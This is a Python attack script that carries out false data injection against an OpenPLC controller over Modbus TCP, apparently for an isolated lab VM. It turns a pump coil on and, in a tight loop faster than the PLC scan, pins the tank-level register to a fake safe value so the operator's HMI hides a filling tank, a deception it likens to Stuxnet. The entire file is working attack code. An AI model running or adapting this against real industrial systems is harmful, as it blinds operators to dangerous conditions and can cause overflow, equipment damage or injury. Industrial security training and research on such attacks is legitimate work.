#!/usr/bin/env python3
"""
False Data Injection against an OpenPLC target over Modbus TCP.

The operator's HMI reads the tank level from holding register 0. This attack
pins that register to a fake, reassuring value while the pump is actually
running (the tank would really be filling toward overflow). The operator sees
a stable, safe-looking level and has no idea the process is in a dangerous
state. This is the HMI-deception pattern at the core of attacks like Stuxnet.

Technical note: the PLC recomputes the level every scan cycle (~100 ms), so a
single write is immediately overwritten. To hold the fake value we re-inject it
in a tight loop, faster than the scan — that loop IS the technique.

Lab use only. Target is an isolated VM.

Dependencies:
    pip install pymodbus --break-system-packages
Usage:
    python3 false_data_injection.py
"""

import time
from pymodbus.client import ModbusTcpClient

PLC = "10.0.2.4"      # OpenPLC target (adjust to your lab IP)
PORT = 502
COIL = 0              # coil 0  = pump actuator
REG = 0               # holding register 0 = tank level (what the HMI shows)

FAKE_LEVEL = 200      # the reassuring value shown to the operator
DURATION = 30         # seconds of injection
PERIOD = 0.05         # re-inject every 50 ms (faster than the PLC scan)

client = ModbusTcpClient(PLC, port=PORT)
client.connect()

print("[*] False Data Injection - lab only")
print(f"[+] Turning the pump ON (real process starts filling)")
client.write_coil(COIL, True)          # the real, dangerous action

print(f"[+] Pinning level register to fake value {FAKE_LEVEL} for {DURATION}s")
print("[i] The operator's HMI will show a stable, safe-looking level.")

end = time.time() + DURATION
while time.time() < end:
    client.write_register(REG, FAKE_LEVEL)   # Modbus Func 6 - Write Single Register
    time.sleep(PERIOD)

print("[+] Injection finished. Restoring: pump OFF.")
client.write_coil(COIL, False)
client.close()
print("[*] Done. Compare what the operator saw with what really happened.")
